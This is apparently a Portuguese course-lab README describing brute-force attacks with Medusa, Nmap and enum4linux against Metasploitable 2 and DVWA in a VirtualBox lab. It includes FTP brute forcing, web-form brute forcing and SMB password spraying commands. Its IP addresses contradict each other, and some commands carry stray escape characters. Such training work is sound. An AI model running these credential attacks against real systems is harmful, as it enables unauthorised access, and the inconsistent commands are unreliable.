# dio-lab-brute-force-medusa
Desafio Dio Cyber Segurança
Ambiente
·	Virtualizador: Oracle VM VirtualBox
·	Configuração de Rede: Rede Interna / Host-Only (`192.168.56.0/24`)
·	Máquina Atacante: Kali Linux (`192.168.1.110`)
·	Máquina Alvo: Metasploitable 2 (`192.168.1.111`)
---

Ferramentas Utilizadas
·	Nmap: Descoberta de portas abertas e enumeração de versões de serviços.
·	Medusa: Ferramenta modular e paralela para auditoria de autenticação (força bruta).
·	Enum4linux: Enumeração de informações e usuários via protocolo SMB.
·	DVWA (Damn Vulnerable Web Application): Aplicação web intencionalmente vulnerável utilizada para testes de força bruta em formulários.
---
Estrutura do Repositório
```text

├── README.md

├── wordlists/

│   ├── usuarios.txt

│   └── senhas.txt

└── images/

&#x20;   └── (capturas de tela dos testes realizados)

```
---

Cenários Executados

1. Reconhecimento e Mapeamento de Serviços
Varredura inicial com o Nmap para identificar as portas e serviços ativos na máquina alvo:
```bash

nmap -sV -p 21,80,139,445 192.168.1.110

```
·	Serviços identificados:
·	`21/tcp` — FTP (vsftpd 2.3.4)
·	`80/tcp` — HTTP (Apache httpd 2.2.8)
·	`139/tcp` e `445/tcp` — SMB (Samba smbd 3.X - 4.X)
---
2. Ataque de Força Bruta em FTP (Porta 21)
Execução do Medusa utilizando wordlists simples (`usuarios.txt` e `senhas.txt`) contra o serviço FTP:
```bash

medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4

```
·	Credencial encontrada: `msfadmin:msfadmin`
·	Validação de acesso: Conexão realizada manualmente via terminal:
```bash

&#x20; ftp 192.168.1.111

&#x20; ```

\---

3\. Automação de Força Bruta em Formulário Web - DVWA (Porta 80)

Com o nível de segurança do DVWA configurado em Low e o cookie de sessão (`PHPSESSID`) capturado pelo navegador, o ataque foi automatizado com o módulo `web-form`:

```bash

medusa -h 192.168.1.111 -u admin -P wordlists/senhas.txt -M web-form -m FORM:"dvwa/vulnerabilities/brute/?username=^USER^\\\\\\\&password=^PASS^\\\\\\\&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect." -m COOKIE:"PHPSESSID=seu\\\\\\\_cookie\\\\\\\_aqui; security=low"

```
·	Credencial encontrada: `admin:password`
·	Validação de acesso: Login efetuado com sucesso na interface web do DVWA.
---
4. Enumeração de Usuários e Password Spraying em SMB (Porta 445)
Para evitar bloqueios de conta por múltiplas tentativas falhas em um único usuário, primeiro foram enumeradas as contas locais com o Enum4linux:
```bash

enum4linux -U 192.168.1.111

```
Em seguida, aplicou-se a técnica de Password Spraying (testando uma senha comum contra vários usuários) utilizando o módulo `smbnt`:
```bash

medusa -h 192.168.1.111 -U wordlists/usuarios.txt -p msfadmin -M smbnt

```
·	Credencial encontrada: `msfadmin:msfadmin`
·	Validação de acesso: Listagem dos compartilhamentos SMB confirmada via terminal:
```bash

&#x20; smbclient -L //192.168.1.111 -U msfadmin

&#x20; ```

\---




